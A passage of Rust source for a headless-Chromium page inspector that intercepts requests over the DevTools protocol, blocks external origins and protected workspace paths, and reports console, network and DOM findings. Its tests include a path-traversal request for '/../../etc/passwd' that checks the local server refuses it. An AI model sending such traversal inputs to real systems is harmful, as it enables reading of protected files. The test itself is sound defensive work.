) -> (Option<&'b str>, Vec<&'a ConsoleEntry>) {
    let active = console_filter.map(str::trim).filter(|f| !f.is_empty());
    let needle = active.map(|f| f.to_ascii_lowercase());
    let filtered = entries
        .iter()
        .filter(|e| match &needle {
            None => true,
            Some(f) => {
                e.text.to_ascii_lowercase().contains(f)
                    || e.kind.to_ascii_lowercase().contains(f)
            }
        })
        .collect();
    (active, filtered)
}

fn url_matches_origin_base(url: &str, base: &str) -> bool {
    if let Some(rest) = url.strip_prefix(base) {
        return rest.is_empty() || rest.starts_with(['/', '?', '#']);
    }
    false
}

fn extract_origin(url_str: &str) -> Option<String> {
    let parsed = Url::parse(url_str).ok()?;
    if !matches!(parsed.scheme(), "http" | "https") {
        return None;
    }
    let host = parsed.host_str()?.to_ascii_lowercase();
    let port = parsed.port_or_known_default()?;
    Some(format!("{}://{host}:{port}", parsed.scheme()))
}

fn format_display_origin(url_str: &str) -> Option<String> {
    let parsed = Url::parse(url_str).ok()?;
    if !matches!(parsed.scheme(), "http" | "https") {
        return None;
    }
    let host = parsed.host_str()?.to_ascii_lowercase();
    match parsed.port() {
        Some(p) => Some(format!("{}://{host}:{p}", parsed.scheme())),
        None => Some(format!("{}://{host}", parsed.scheme())),
    }
}

fn is_loopback_http_url(url_str: &str) -> bool {
    let Ok(parsed) = Url::parse(url_str) else {
        return false;
    };
    if !matches!(parsed.scheme(), "http" | "https") {
        return false;
    }
    match parsed.host() {
        Some(Host::Domain(d)) => {
            let lower = d.to_ascii_lowercase();
            lower == "localhost" || lower.ends_with(".localhost")
        }
        Some(Host::Ipv4(ip)) => ip.is_loopback(),
        Some(Host::Ipv6(ip)) => ip.is_loopback(),
        None => false,
    }
}

#[allow(clippy::too_many_arguments)]
fn decide_browser_fetch(
    req_url: &str,
    canon_workspace_root: &Path,
    allow_workspace_file_urls: bool,
    ephemeral_base: Option<&str>,
    allowed_origin: Option<&str>,
    allow_localhost: bool,
    allow_external: bool,
    validator: Option<UrlValidator<'_>>,
) -> FetchDecision {
    if req_url == "about:blank"
        || req_url.starts_with("data:")
        || req_url.starts_with("chrome-error://")
    {
        return FetchDecision::Continue;
    }

    if req_url.starts_with("file://") {
        if !allow_workspace_file_urls {
            return FetchDecision::Fail("AccessDenied");
        }
        let Ok(parsed) = Url::parse(req_url) else {
            return FetchDecision::Fail("AccessDenied");
        };
        let Ok(file_path) = parsed.to_file_path() else {
            return FetchDecision::Fail("AccessDenied");
        };
        if is_protected_workspace_path(&file_path, canon_workspace_root) {
            return FetchDecision::Fail("AccessDenied");
        }
        let Some(resolved) = resolve_path_for_containment(&file_path) else {
            return FetchDecision::Fail("AccessDenied");
        };
        if !resolved.starts_with(canon_workspace_root)
            || is_protected_workspace_path(&resolved, canon_workspace_root)
        {
            return FetchDecision::Fail("AccessDenied");
        }
        if !resolved.exists() {
            return FetchDecision::Fail("FileNotFound");
        }
        return FetchDecision::Continue;
    }

    if req_url.starts_with("http://") || req_url.starts_with("https://") {
        if let Some(base) = ephemeral_base {
            if url_matches_origin_base(req_url, base) {
                return FetchDecision::Continue;
            }
        }
        if !allow_external {
            let req_origin = extract_origin(req_url);
            let same_origin = req_origin.is_some() && req_origin.as_deref() == allowed_origin;
            let allowed_loopback = allow_localhost && is_loopback_http_url(req_url);
            if !same_origin && !allowed_loopback {
                return FetchDecision::FailExternal("BlockedByClient");
            }
        }
        if let Some(check) = validator {
            if check(req_url, &[], allow_localhost).is_err() {
                return FetchDecision::Fail("BlockedByClient");
            }
        }
        return FetchDecision::Continue;
    }

    FetchDecision::Fail("BlockedByClient")
}

impl<'a> CdpClient<'a> {
    fn decide_fetch(&self, req_url: &str) -> FetchDecision {
        decide_browser_fetch(
            req_url,
            &self.canon_workspace_root,
            self.allow_workspace_file_urls,
            self.ephemeral_base.as_deref(),
            self.allowed_origin.as_deref(),
            self.allow_localhost,
            self.allow_external,
            self.validator,
        )
    }

    async fn flush_pending_fetches(&mut self) {
        let items = std::mem::take(&mut self.pending_fetches);
        for (request_id, decision) in items {
            let id = self.next_id;
            self.next_id += 1;
            self.ignored_ids.insert(id);
            let payload = match decision {
                FetchDecision::Continue => json!({
                    "id": id,
                    "method": "Fetch.continueRequest",
                    "params": { "requestId": request_id }
                }),
                FetchDecision::Fail(reason) | FetchDecision::FailExternal(reason) => json!({
                    "id": id,
                    "method": "Fetch.failRequest",
                    "params": { "requestId": request_id, "errorReason": reason }
                }),
            };
            let _ = self.ws.send(Message::text(payload.to_string())).await;
        }
    }

    fn handle_event(&mut self, msg: &Value) {
        let Some(method) = msg.get("method").and_then(|m| m.as_str()) else {
            return;
        };
        let params = msg.get("params").unwrap_or(&Value::Null);
        match method {
            "Fetch.requestPaused" => {
                let request_id = params
                    .get("requestId")
                    .and_then(|v| v.as_str())
                    .unwrap_or("")
                    .to_string();
                if request_id.is_empty() {
                    return;
                }
                let req_url = params
                    .pointer("/request/url")
                    .and_then(|v| v.as_str())
                    .unwrap_or("");
                let decision = self.decide_fetch(req_url);
                match decision {
                    FetchDecision::Continue => {}
                    FetchDecision::Fail(reason) => {
                        let entry = format!("[fetch-blocked] {req_url} -> {reason}");
                        self.blocked_requests.push(entry.clone());
                        self.failed_requests.push(entry);
                    }
                    FetchDecision::FailExternal(reason) => {
                        let origin = format_display_origin(req_url)
                            .unwrap_or_else(|| req_url.to_string());
                        if !self.blocked_external_origins.contains(&origin) {
                            self.blocked_external_origins.push(origin.clone());
                        }
                        self.blocked_requests
                            .push(format!("[external-blocked] {origin} -> {reason}"));
                        self.failed_requests.push(format!(
                            "[external-blocked] {origin} -> {reason} (pass --allow-browser-external to allow)"
                        ));
                    }
                }
                self.pending_fetches.push((request_id, decision));
            }
            "Runtime.consoleAPICalled" => {
                if self.console_entries.len() >= MAX_CONSOLE_CAPTURE {
                    self.dropped_console += 1;
                    return;
                }
                let kind = params
                    .get("type")
                    .and_then(|t| t.as_str())
                    .unwrap_or("log")
                    .to_string();
                let text = params
                    .get("args")
                    .and_then(|a| a.as_array())
                    .map(|arr| {
                        arr.iter()
                            .map(|arg| {
                                arg.get("value")
                                    .map(|v| match v {
                                        Value::String(s) => s.clone(),
                                        other => other.to_string(),
                                    })
                                    .or_else(|| arg.get("description").and_then(|d| d.as_str()).map(|s| s.to_string()))
                                    .unwrap_or_default()
                            })
                            .collect::<Vec<_>>()
                            .join(" ")
                    })
                    .unwrap_or_default();
                let location = params
                    .pointer("/stackTrace/callFrames/0")
                    .map(|f| {
                        let url = f.get("url").and_then(|u| u.as_str()).unwrap_or("");
                        let short = url.rsplit('/').next().unwrap_or(url);
                        let line = f.get("lineNumber").and_then(|l| l.as_u64()).unwrap_or(0);
                        if short.is_empty() {
                            String::new()
                        } else {
                            format!("{short}:{line}")
                        }
                    })
                    .unwrap_or_default();
                self.console_entries.push(ConsoleEntry {
                    ms: self.start_time.elapsed().as_millis(),
                    kind,
                    text: truncate_text(&text, MAX_LOG_LINE_CHARS),
                    location,
                });
            }
            "Runtime.exceptionThrown" => {
                let desc = params
                    .pointer("/exceptionDetails/exception/description")
                    .or_else(|| params.pointer("/exceptionDetails/text"))
                    .and_then(|v| v.as_str())
                    .unwrap_or("Uncaught exception");
                self.page_errors.push(desc.to_string());
            }
            "Network.responseReceived" => {
                let status = params
                    .pointer("/response/status")
                    .and_then(|s| s.as_u64())
                    .unwrap_or(0) as u16;
                let url = params
                    .pointer("/response/url")
                    .and_then(|u| u.as_str())
                    .unwrap_or("");
                let rtype = params
                    .get("type")
                    .and_then(|t| t.as_str())
                    .unwrap_or("other");
                if self.main_status.is_none()
                    && (rtype == "Document" || url == self.main_url)
                    && !self.main_url.starts_with("file://")
                {
                    self.main_status = Some(status);
                }
                if status >= 400 {
                    self.http_errors.push(format!("{status} {url} [{rtype}]"));
                }
            }
            "Network.loadingFailed" => {
                let err = params
                    .get("errorText")
                    .and_then(|e| e.as_str())
                    .unwrap_or("loading failed");
                let rtype = params
                    .get("type")
                    .and_then(|t| t.as_str())
                    .unwrap_or("other");
                self.failed_requests.push(format!("[{rtype}] -> {err}"));
            }
            _ => {}
        }
    }

    async fn call(&mut self, method: &str, params: Value, timeout: Duration) -> Result<Value, String> {
        let id = self.next_id;
        self.next_id += 1;
        let payload = json!({ "id": id, "method": method, "params": params });
        self.ws
            .send(Message::text(payload.to_string()))
            .await
            .map_err(|e| format!("CDP send error ({method}): {e}"))?;

        let deadline = tokio::time::Instant::now() + timeout;
        loop {
            let remaining = deadline.saturating_duration_since(tokio::time::Instant::now());
            if remaining.is_zero() {
                return Err(format!("CDP timeout waiting for {method}"));
            }
            let frame = tokio::time::timeout(remaining, self.ws.next())
                .await
                .map_err(|_| format!("CDP timeout waiting for {method}"))?;
            let Some(Ok(msg)) = frame else {
                return Err(format!("CDP connection closed while waiting for {method}"));
            };
            if let Message::Text(txt) = msg {
                let Ok(val) = serde_json::from_str::<Value>(txt.as_str()) else {
                    continue;
                };
                if let Some(msg_id) = val.get("id").and_then(|v| v.as_u64()) {
                    if msg_id == id {
                        if let Some(err) = val.get("error") {
                            return Err(format!("CDP error ({method}): {err}"));
                        }
                        return Ok(val.get("result").cloned().unwrap_or(Value::Null));
                    }
                    if self.ignored_ids.remove(&msg_id) {
                        continue;
                    }
                }
                self.handle_event(&val);
                self.flush_pending_fetches().await;
            }
        }
    }

    async fn enable_fetch_interception(&mut self, timeout: Duration) -> Result<(), String> {
        self.call(
            "Fetch.enable",
            json!({ "patterns": [{ "urlPattern": "*" }] }),
            timeout,
        )
        .await
        .map(|_| ())
        .map_err(|e| format!("Security Block: failed to enable CDP Fetch interception: {e}"))
    }

    async fn enable_fetch_and_navigate(
        &mut self,
        nav_url: &str,
        (vp_w, vp_h, is_mobile): (u32, u32, bool),
        timeout: Duration,
    ) -> Result<(), String> {
        let _ = self.call("Page.enable", json!({}), timeout).await;
        let _ = self.call("Runtime.enable", json!({}), timeout).await;
        let _ = self.call("Network.enable", json!({}), timeout).await;
        self.enable_fetch_interception(timeout).await?;
        let _ = self
            .call(
                "Emulation.setDeviceMetricsOverride",
                json!({
                    "width": vp_w,
                    "height": vp_h,
                    "deviceScaleFactor": 1,
                    "mobile": is_mobile
                }),
                timeout,
            )
            .await;
        let _ = self
            .call("Page.navigate", json!({ "url": nav_url }), timeout)
            .await;
        Ok(())
    }

    async fn drain_events(&mut self, duration: Duration) {
        let deadline = tokio::time::Instant::now() + duration;
        loop {
            self.flush_pending_fetches().await;
            let remaining = deadline.saturating_duration_since(tokio::time::Instant::now());
            if remaining.is_zero() {
                break;
            }
            match tokio::time::timeout(remaining, self.ws.next()).await {
                Ok(Some(Ok(Message::Text(txt)))) => {
                    if let Ok(val) = serde_json::from_str::<Value>(txt.as_str()) {
                        if let Some(msg_id) = val.get("id").and_then(|v| v.as_u64()) {
                            self.ignored_ids.remove(&msg_id);
                            continue;
                        }
                        self.handle_event(&val);
                        self.flush_pending_fetches().await;
                    }
                }
                _ => break,
            }
        }
    }
}

#[allow(clippy::too_many_arguments)]
async fn run_cdp_session(
    chromium_bin: &Path,
    workspace_root: &Path,
    display_target: &str,
    nav_url: &str,
    mode_label: &str,
    (vp_w, vp_h, is_mobile): (u32, u32, bool),
    options: &BrowserOptions,
    allow_workspace_file_urls: bool,
    ephemeral_base: Option<&str>,
    allowed_origin: Option<&str>,
    host_resolver_rule: Option<&str>,
    screenshot_out_path: Option<&Path>,
    validator: Option<UrlValidator<'_>>,
) -> BrowserInspectionResult {
    let profile = match TempProfileDir::create() {
        Ok(profile) => profile,
        Err(error) => {
            return BrowserInspectionResult {
                report: format!("Failed creating Chromium profile: {error}"),
                screenshot_png: None,
                saved_screenshot: None,
                http_status: None,
                console_error_count: 0,
                page_error_count: 0,
                chromium_used: false,
                chromium_path: Some(chromium_bin.to_path_buf()),
            };
        }
    };
    let timeout = Duration::from_secs(options.timeout_secs.clamp(2, 60));
    let mut cmd = Command::new(chromium_bin);
    cmd.args([
        "--headless=new",
        "--no-sandbox",
        "--no-first-run",
        "--no-default-browser-check",
        "--disable-gpu",
        "--disable-dev-shm-usage",
        "--disable-extensions",
        "--disable-background-networking",
        "--remote-debugging-port=0",
        "--proxy-bypass-list=<-loopback>,localhost,127.0.0.1",
    ]);
    profile.configure(&mut cmd);
    if let Some(rule) = host_resolver_rule {
        cmd.arg(format!("--host-resolver-rules={rule}"));
    }
    cmd.arg("about:blank")
        .stdout(Stdio::null())
        .stderr(Stdio::piped())
        .kill_on_drop(true);
    #[cfg(unix)]
    cmd.process_group(0);

    let mut child = match cmd.spawn() {
        Ok(c) => c,
        Err(e) => {
            return BrowserInspectionResult {
                report: format!("Error launching Chromium '{}': {e}", chromium_bin.display()),
                screenshot_png: None,
                saved_screenshot: None,
                http_status: None,
                console_error_count: 0,
                page_error_count: 0,
                chromium_used: false,
                chromium_path: Some(chromium_bin.to_path_buf()),
            };
        }
    };

    // Parse "DevTools listening on ws://127.0.0.1:<port>/..." from stderr.
    let debug_port = match read_devtools_port(&mut child, Duration::from_secs(25)).await {
        Ok(p) => p,
        Err(e) => {
            kill_and_reap_process_group(&mut child).await;
            return BrowserInspectionResult {
                report: format!("Error connecting to Chromium DevTools: {e}"),
                screenshot_png: None,
                saved_screenshot: None,
                http_status: None,
                console_error_count: 0,
                page_error_count: 0,
                chromium_used: false,
                chromium_path: Some(chromium_bin.to_path_buf()),
            };
        }
    };

    let page_ws_url = match find_page_ws_url(debug_port).await {
        Ok(u) => u,
        Err(e) => {
            kill_and_reap_process_group(&mut child).await;
            return BrowserInspectionResult {
                report: format!("Error locating Chromium page target: {e}"),
                screenshot_png: None,
                saved_screenshot: None,
                http_status: None,
                console_error_count: 0,
                page_error_count: 0,
                chromium_used: false,
                chromium_path: Some(chromium_bin.to_path_buf()),
            };
        }
    };

    let (ws, _) = match connect_async(&page_ws_url).await {
        Ok(pair) => pair,
        Err(e) => {
            kill_and_reap_process_group(&mut child).await;
            return BrowserInspectionResult {
                report: format!("Error opening CDP WebSocket: {e}"),
                screenshot_png: None,
                saved_screenshot: None,
                http_status: None,
                console_error_count: 0,
                page_error_count: 0,
                chromium_used: false,
                chromium_path: Some(chromium_bin.to_path_buf()),
            };
        }
    };

    let canon_ws = workspace_root
        .canonicalize()
        .unwrap_or_else(|_| workspace_root.to_path_buf());
    let mut cdp = CdpClient {
        ws,
        next_id: 1,
        ignored_ids: HashSet::new(),
        pending_fetches: Vec::new(),
        canon_workspace_root: canon_ws,
        allow_workspace_file_urls,
        ephemeral_base: ephemeral_base.map(|s| s.to_string()),
        allowed_origin: allowed_origin.map(|s| s.to_string()),
        allow_localhost: options.allow_localhost,
        allow_external: options.allow_external,
        validator,
        start_time: Instant::now(),
        console_entries: Vec::new(),
        dropped_console: 0,
        page_errors: Vec::new(),
        failed_requests: Vec::new(),
        blocked_requests: Vec::new(),
        blocked_external_origins: Vec::new(),
        http_errors: Vec::new(),
        main_status: None,
        main_url: nav_url.to_string(),
    };

    if let Err(security_err) = cdp
        .enable_fetch_and_navigate(nav_url, (vp_w, vp_h, is_mobile), timeout)
        .await
    {
        kill_and_reap_process_group(&mut child).await;
        drop(profile);
        return BrowserInspectionResult {
            report: security_err,
            screenshot_png: None,
            saved_screenshot: None,
            http_status: None,
            console_error_count: 0,
            page_error_count: 0,
            chromium_used: false,
            chromium_path: Some(chromium_bin.to_path_buf()),
        };
    }

    // Wait for selector if requested
    let mut selector_warning: Option<String> = None;
    if let Some(ref sel) = options.wait_for_selector {
        let sel_json = serde_json::to_string(sel).unwrap_or_else(|_| "\"\"".to_string());
        let deadline = tokio::time::Instant::now() + timeout;
        let mut found = false;
        while tokio::time::Instant::now() < deadline {
            cdp.drain_events(Duration::from_millis(80)).await;
            if let Ok(res) = cdp
                .call(
                    "Runtime.evaluate",
                    json!({
                        "expression": format!("Boolean(document.querySelector({sel_json}))"),
                        "returnByValue": true
                    }),
                    Duration::from_secs(3),
                )
                .await
            {
                if res.pointer("/result/value").and_then(|v| v.as_bool()) == Some(true) {
                    found = true;
                    break;
                }
            }
        }
        if !found {
            selector_warning = Some(format!(
                "Selector '{sel}' did not appear within {}ms.",
                timeout.as_millis()
            ));
        }
    }

    // Wait for console substring or fixed settle delay
    let mut console_matched: Option<bool> = None;
    if let Some(ref needle_raw) = options.wait_for_console {
        let needle = needle_raw.to_ascii_lowercase();
        let wait_limit = Duration::from_millis(options.wait_ms.max(timeout.as_millis() as u64));
        let deadline = tokio::time::Instant::now() + wait_limit;
        let mut matched = false;
        while tokio::time::Instant::now() < deadline {
            cdp.drain_events(Duration::from_millis(80)).await;
            if cdp
                .console_entries
                .iter()
                .any(|e| e.text.to_ascii_lowercase().contains(&needle))
                || cdp
                    .page_errors
                    .iter()
                    .any(|e| e.to_ascii_lowercase().contains(&needle))
            {
                matched = true;
                break;
            }
        }
        console_matched = Some(matched);
        if matched {
            cdp.drain_events(Duration::from_millis(200)).await;
        }
    } else if options.wait_ms > 0 {
        cdp.drain_events(Duration::from_millis(options.wait_ms.min(15000)))
            .await;
    }

    // Optional click selector
    let mut click_result: Option<String> = None;
    if let Some(ref sel) = options.click_selector {
        let sel_json = serde_json::to_string(sel).unwrap_or_else(|_| "\"\"".to_string());
        let expr = format!(
            "(() => {{ const el = document.querySelector({sel_json}); if (!el) return false; el.click(); return true; }})()"
        );
        match cdp
            .call(
                "Runtime.evaluate",
                json!({ "expression": expr, "returnByValue": true }),
                timeout,
            )
            .await
        {
            Ok(v) if v.pointer("/result/value").and_then(|b| b.as_bool()) == Some(true) => {
                cdp.drain_events(Duration::from_millis(400)).await;
                click_result = Some(format!("Clicked `{sel}` successfully."));
            }
            Ok(_) => click_result = Some(format!("Failed clicking `{sel}`: element not found.")),
            Err(e) => click_result = Some(format!("Failed clicking `{sel}`: {e}")),
        }
    }

    // Optional JS evaluation
    let mut eval_result: Option<String> = None;
    if let Some(ref js) = options.evaluate_js {
        match cdp
            .call(
                "Runtime.evaluate",
                json!({ "expression": js, "returnByValue": true, "awaitPromise": true }),
                timeout,
            )
            .await
        {
            Ok(v) => {
                let raw = v.pointer("/result/value").cloned().unwrap_or(v);
                eval_result = Some(truncate_text(
                    &serde_json::to_string_pretty(&raw).unwrap_or_else(|_| raw.to_string()),
                    3000,
                ));
            }
            Err(e) => {
                eval_result = Some(serde_json::to_string_pretty(&json!({ "evaluation_error": e })).unwrap_or(e));
            }
        }
    }

    // Optional DOM summary
    let mut dom_summary: Option<Value> = None;
    if options.include_dom_summary {
        let dom_js = r#"(() => {
            const doc = document.documentElement;
            const bodyText = document.body ? (document.body.innerText || '') : '';
            const canvases = Array.from(document.querySelectorAll('canvas')).slice(0, 5).map(c => ({
                id: c.id || null, width: c.width, height: c.height,
                clientWidth: c.clientWidth, clientHeight: c.clientHeight,
            }));
            const brokenImages = Array.from(document.querySelectorAll('img'))
                .filter(i => i.complete && i.naturalWidth === 0)
                .slice(0, 5)
                .map(i => i.getAttribute('src') || '(no src)');
            return {
                title: document.title || '',
                readyState: document.readyState,
                scrollWidth: doc ? doc.scrollWidth : 0,
                clientWidth: doc ? doc.clientWidth : 0,
                scrollHeight: doc ? doc.scrollHeight : 0,
                clientHeight: doc ? doc.clientHeight : 0,
                horizontalOverflow: doc ? (doc.scrollWidth > doc.clientWidth) : false,
                canvasCount: document.querySelectorAll('canvas').length,
                canvases,
                brokenImages,
                bodyTextSnippet: bodyText.replace(/\s+/g, ' ').trim().slice(0, 600),
            };
        })()"#;
        if let Ok(v) = cdp
            .call(
                "Runtime.evaluate",
                json!({ "expression": dom_js, "returnByValue": true }),
                timeout,
            )
            .await
        {
            dom_summary = v.pointer("/result/value").cloned();
        }
    }

    // Optional screenshot capture
    let mut screenshot_png: Option<Vec<u8>> = None;
    let mut saved_screenshot: Option<PathBuf> = None;
    if options.capture_screenshot || screenshot_out_path.is_some() {
        if let Ok(v) = cdp
            .call("Page.captureScreenshot", json!({ "format": "png" }), timeout)
            .await
        {
            if let Some(b64) = v.get("data").and_then(|d| d.as_str()) {
                if let Ok(bytes) = base64::engine::general_purpose::STANDARD.decode(b64) {
                    if let Some(out_path) = screenshot_out_path {
                        if let Some(parent) = out_path.parent() {
                            let _ = fs::create_dir_all(parent);
                        }
                        if fs::write(out_path, &bytes).is_ok() {
                            saved_screenshot = Some(out_path.to_path_buf());
                        }
                    }
                    screenshot_png = Some(bytes);
                }
            }
        }
    }

    kill_and_reap_process_group(&mut child).await;
    drop(profile);

    let console_err_count = cdp
        .console_entries
        .iter()
        .filter(|e| matches!(e.kind.as_str(), "error" | "assert"))
        .count();
    let console_warn_count = cdp
        .console_entries
        .iter()
        .filter(|e| e.kind == "warning")
        .count();

    let mut lines = vec![
        format!("### Browser Inspection: `{display_target}`"),
        format!(
            "- **Mode**: {mode_label} | **Viewport**: {vp_w}x{vp_h} | **HTTP Status**: {}",
            cdp.main_status
                .map(|s| s.to_string())
                .unwrap_or_else(|| "N/A (file/inline)".to_string())
        ),
        format!("- **URL**: `{nav_url}`"),
        format!(
            "- **Health Summary**: Console={} (errors={console_err_count}, warnings={console_warn_count}) | Uncaught PageErrors={} | Failed Requests={} | HTTP>=400={}",
            cdp.console_entries.len() + cdp.dropped_console,
            cdp.page_errors.len(),
            cdp.failed_requests.len(),
            cdp.http_errors.len()
        ),
    ];

    if let Some(ref needle) = options.wait_for_console {
        let status_txt = if console_matched == Some(true) {
            "MATCHED"
        } else {
            "NOT MATCHED before timeout"
        };
        lines.push(format!("- **Wait for Console (`{needle}`)**: **{status_txt}**"));
    }
    if let Some(warn) = selector_warning {
        lines.push(format!("- **Selector Warning**: {warn}"));
    }
    if let Some(ref sp) = saved_screenshot {
        lines.push(format!("- **Screenshot Saved**: `{}`", sp.display()));
    }
    if !cdp.blocked_external_origins.is_empty() {
        lines.push(format!(
            "- **External Requests Blocked**: {} request(s) across {} origin(s) ({}) — cross-origin requests are blocked by default; pass `--allow-browser-external` to opt in.",
            cdp.blocked_requests.len(),
            cdp.blocked_external_origins.len(),
            cdp.blocked_external_origins.join(", ")
        ));
    } else if !cdp.blocked_requests.is_empty() {
        lines.push(format!(
            "- **Blocked Requests**: {} request(s) blocked by browser security policy.",
            cdp.blocked_requests.len()
        ));
    }

    let total_captured = cdp.console_entries.len();
    let (active_filter, displayed_logs) =
        filter_console_entries(&cdp.console_entries, options.console_filter.as_deref());

    if let Some(raw_filt) = active_filter {
        lines.push(format!(
            "\n#### Console Output (filtered by `{raw_filt}`: {}/{total_captured} entries)",
            displayed_logs.len()
        ));
    } else {
        lines.push("\n#### Console Output".to_string());
    }
    if displayed_logs.is_empty() {
        if let Some(raw_filt) = active_filter {
            lines.push(format!(
                "*(No console messages matched filter `{raw_filt}` out of {total_captured} captured)*"
            ));
        } else {
            lines.push("*(No console messages captured)*".to_string());
        }
    } else {
        for e in displayed_logs {
            let loc = if e.location.is_empty() {
                String::new()
            } else {
                format!(" ({})", e.location)
            };
            lines.push(format!("- `[+{}ms]` **[{}]** {}{loc}", e.ms, e.kind, e.text));
        }
        if cdp.dropped_console > 0 {
            lines.push(format!(
                "- *[... {} additional console messages omitted (cap={MAX_CONSOLE_CAPTURE})]*",
                cdp.dropped_console
            ));
        }
    }

    if !cdp.page_errors.is_empty() {
        lines.push("\n#### Uncaught Page Errors".to_string());
        for err in cdp.page_errors.iter().take(25) {
            lines.push(format!("- `{}`", truncate_text(err, 800)));
        }
    }
    if !cdp.failed_requests.is_empty() || !cdp.http_errors.is_empty() {
        lines.push("\n#### Network / HTTP Errors".to_string());
        for r in cdp.failed_requests.iter().take(25) {
            lines.push(format!("- Failed: {r}"));
        }
        for h in cdp.http_errors.iter().take(25) {
            lines.push(format!("- HTTP Error: {h}"));
        }
    }
    if let Some(cr) = click_result {
        lines.push(format!("\n#### Click Action\n{cr}"));
    }
    if let Some(er) = eval_result {
        lines.push(format!("\n#### JavaScript Evaluation\n```json\n{er}\n```"));
    }
    if let Some(dom) = dom_summary {
        lines.push("\n#### DOM & Layout Check".to_string());
        let title = dom.get("title").and_then(|v| v.as_str()).unwrap_or("");
        let ready = dom.get("readyState").and_then(|v| v.as_str()).unwrap_or("");
        let sw = dom.get("scrollWidth").and_then(|v| v.as_i64()).unwrap_or(0);
        let sh = dom.get("scrollHeight").and_then(|v| v.as_i64()).unwrap_or(0);
        let cw = dom.get("clientWidth").and_then(|v| v.as_i64()).unwrap_or(0);
        let ch = dom.get("clientHeight").and_then(|v| v.as_i64()).unwrap_or(0);
        let overflow = if dom.get("horizontalOverflow").and_then(|v| v.as_bool()) == Some(true) {
            "YES (horizontal scroll detected)"
        } else {
            "No"
        };
        lines.push(format!(
            "- **Title**: {} | **ReadyState**: {ready}",
            if title.is_empty() { "(empty)" } else { title }
        ));
        lines.push(format!(
            "- **Dimensions**: {sw}x{sh} (client {cw}x{ch}) | **Horizontal Overflow**: {overflow}"
        ));
        if let Some(cnt) = dom.get("canvasCount").and_then(|v| v.as_i64()).filter(|&c| c > 0) {
            let canvases = dom.get("canvases").cloned().unwrap_or(Value::Array(vec![]));
            lines.push(format!("- **Canvases ({cnt})**: `{canvases}`"));
        }
        if let Some(imgs) = dom.get("brokenImages").and_then(|v| v.as_array()).filter(|a| !a.is_empty()) {
            lines.push(format!("- **Broken Images**: `{}`", Value::Array(imgs.clone())));
        }
        if let Some(snippet) = dom.get("bodyTextSnippet").and_then(|v| v.as_str()).filter(|s| !s.is_empty()) {
            lines.push(format!("- **Visible Text Preview**: {snippet}"));
        }
    }

    BrowserInspectionResult {
        report: lines.join("\n"),
        screenshot_png,
        saved_screenshot,
        http_status: cdp.main_status,
        console_error_count: console_err_count,
        page_error_count: cdp.page_errors.len(),
        chromium_used: true,
        chromium_path: Some(chromium_bin.to_path_buf()),
    }
}

async fn read_devtools_port(child: &mut tokio::process::Child, timeout: Duration) -> Result<u16, String> {
    use tokio::io::{AsyncBufReadExt, BufReader};
    let stderr = child
        .stderr
        .take()
        .ok_or_else(|| "Chromium stderr pipe unavailable.".to_string())?;
    let mut lines = BufReader::new(stderr).lines();
    let deadline = tokio::time::Instant::now() + timeout;
    while tokio::time::Instant::now() < deadline {
        let rem = deadline.saturating_duration_since(tokio::time::Instant::now());
        match tokio::time::timeout(rem, lines.next_line()).await {
            Ok(Ok(Some(line))) => {
                if let Some(idx) = line.find("ws://127.0.0.1:") {
                    let rest = &line[idx + "ws://127.0.0.1:".len()..];
                    let port_str: String = rest.chars().take_while(|c| c.is_ascii_digit()).collect();
                    if let Ok(port) = port_str.parse::<u16>() {
                        return Ok(port);
                    }
                }
            }
            Ok(Ok(None)) => break,
            _ => break,
        }
    }
    Err("Timed out waiting for Chromium DevTools port.".to_string())
}

async fn find_page_ws_url(port: u16) -> Result<String, String> {
    let client = Client::builder()
        .no_proxy()
        .timeout(Duration::from_secs(5))
        .build()
        .map_err(|e| format!("HTTP client error: {e}"))?;
    let url = format!("http://127.0.0.1:{port}/json/list");
    for _ in 0..10 {
        if let Ok(resp) = client.get(&url).send().await {
            if let Ok(text) = resp.text().await {
                if let Ok(list) = serde_json::from_str::<Vec<Value>>(&text) {
                    if let Some(ws) = list
                        .iter()
                        .find(|t| t.get("type").and_then(|v| v.as_str()) == Some("page"))
                        .and_then(|t| t.get("webSocketDebuggerUrl").and_then(|v| v.as_str()))
                    {
                        return Ok(ws.to_string());
                    }
                }
            }
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    Err("No CDP page target found.".to_string())
}

#[cfg(test)]
mod tests {
    use super::*;
    use tempfile::tempdir;

    #[cfg(target_os = "linux")]
    #[test]
    fn chromium_uses_a_private_short_socket_directory_for_a_deep_workspace() {
        use std::os::unix::fs::PermissionsExt;

        let root = tempdir().unwrap();
        let deep = root.path().join("a".repeat(96));
        fs::create_dir(&deep).unwrap();
        let profile = TempProfileDir::create_in(&deep).unwrap();
        let mut command = Command::new("chromium");
        profile.configure(&mut command);
        let tmp = command.as_std().get_envs()
            .find(|(key, _)| *key == "TMPDIR")
            .and_then(|(_, value)| value)
            .map(Path::new)
            .expect("Chromium must have an isolated temporary socket directory");
        assert_eq!(tmp, profile.0.path());
        assert!(tmp.as_os_str().len() + 60 < 108, "{tmp:?}");
        assert_eq!(fs::metadata(tmp).unwrap().permissions().mode() & 0o777, 0o700);
    }

    #[test]
    fn mime_types_cover_wasm_and_esm() {
        assert_eq!(mime_type_for_path(Path::new("mod.wasm")), "application/wasm");
        assert!(mime_type_for_path(Path::new("app.js")).contains("javascript"));
        assert!(mime_type_for_path(Path::new("app.mjs")).contains("javascript"));
        assert!(mime_type_for_path(Path::new("style.css")).contains("text/css"));
        assert!(mime_type_for_path(Path::new("data.json")).contains("application/json"));
        assert_eq!(mime_type_for_path(Path::new("icon.svg")), "image/svg+xml");
    }

    #[tokio::test]
    async fn ephemeral_server_serves_wasm_mime_and_blocks_traversal() {
        let dir = tempdir().unwrap();
        fs::write(dir.path().join("test.wasm"), b"\0asm\x01\0\0\0").unwrap();
        let (base, tx) = start_ephemeral_http_server(dir.path().to_path_buf())
            .await
            .unwrap();
        let client = Client::builder().no_proxy().build().unwrap();
        let resp = client.get(format!("{base}/test.wasm")).send().await.unwrap();
        assert_eq!(resp.status().as_u16(), 200);
        assert_eq!(
            resp.headers()
                .get("content-type")
                .and_then(|v| v.to_str().ok()),
            Some("application/wasm")
        );
        let not_found = client.get(format!("{base}/../../etc/passwd")).send().await.unwrap();
        assert_eq!(not_found.status().as_u16(), 404);
        let _ = tx.send(());
    }

    #[tokio::test]
    async fn inspects_local_html_with_serve_local_dir() {
        let dir = tempdir().unwrap();
        let html = dir.path().join("index.html");
        fs::write(
            &html,
            "<!doctype html><html><head><title>CC Test</title></head><body><h1>Ready</h1><script>console.log('BOOT_OK');</script></body></html>",
        )
        .unwrap();

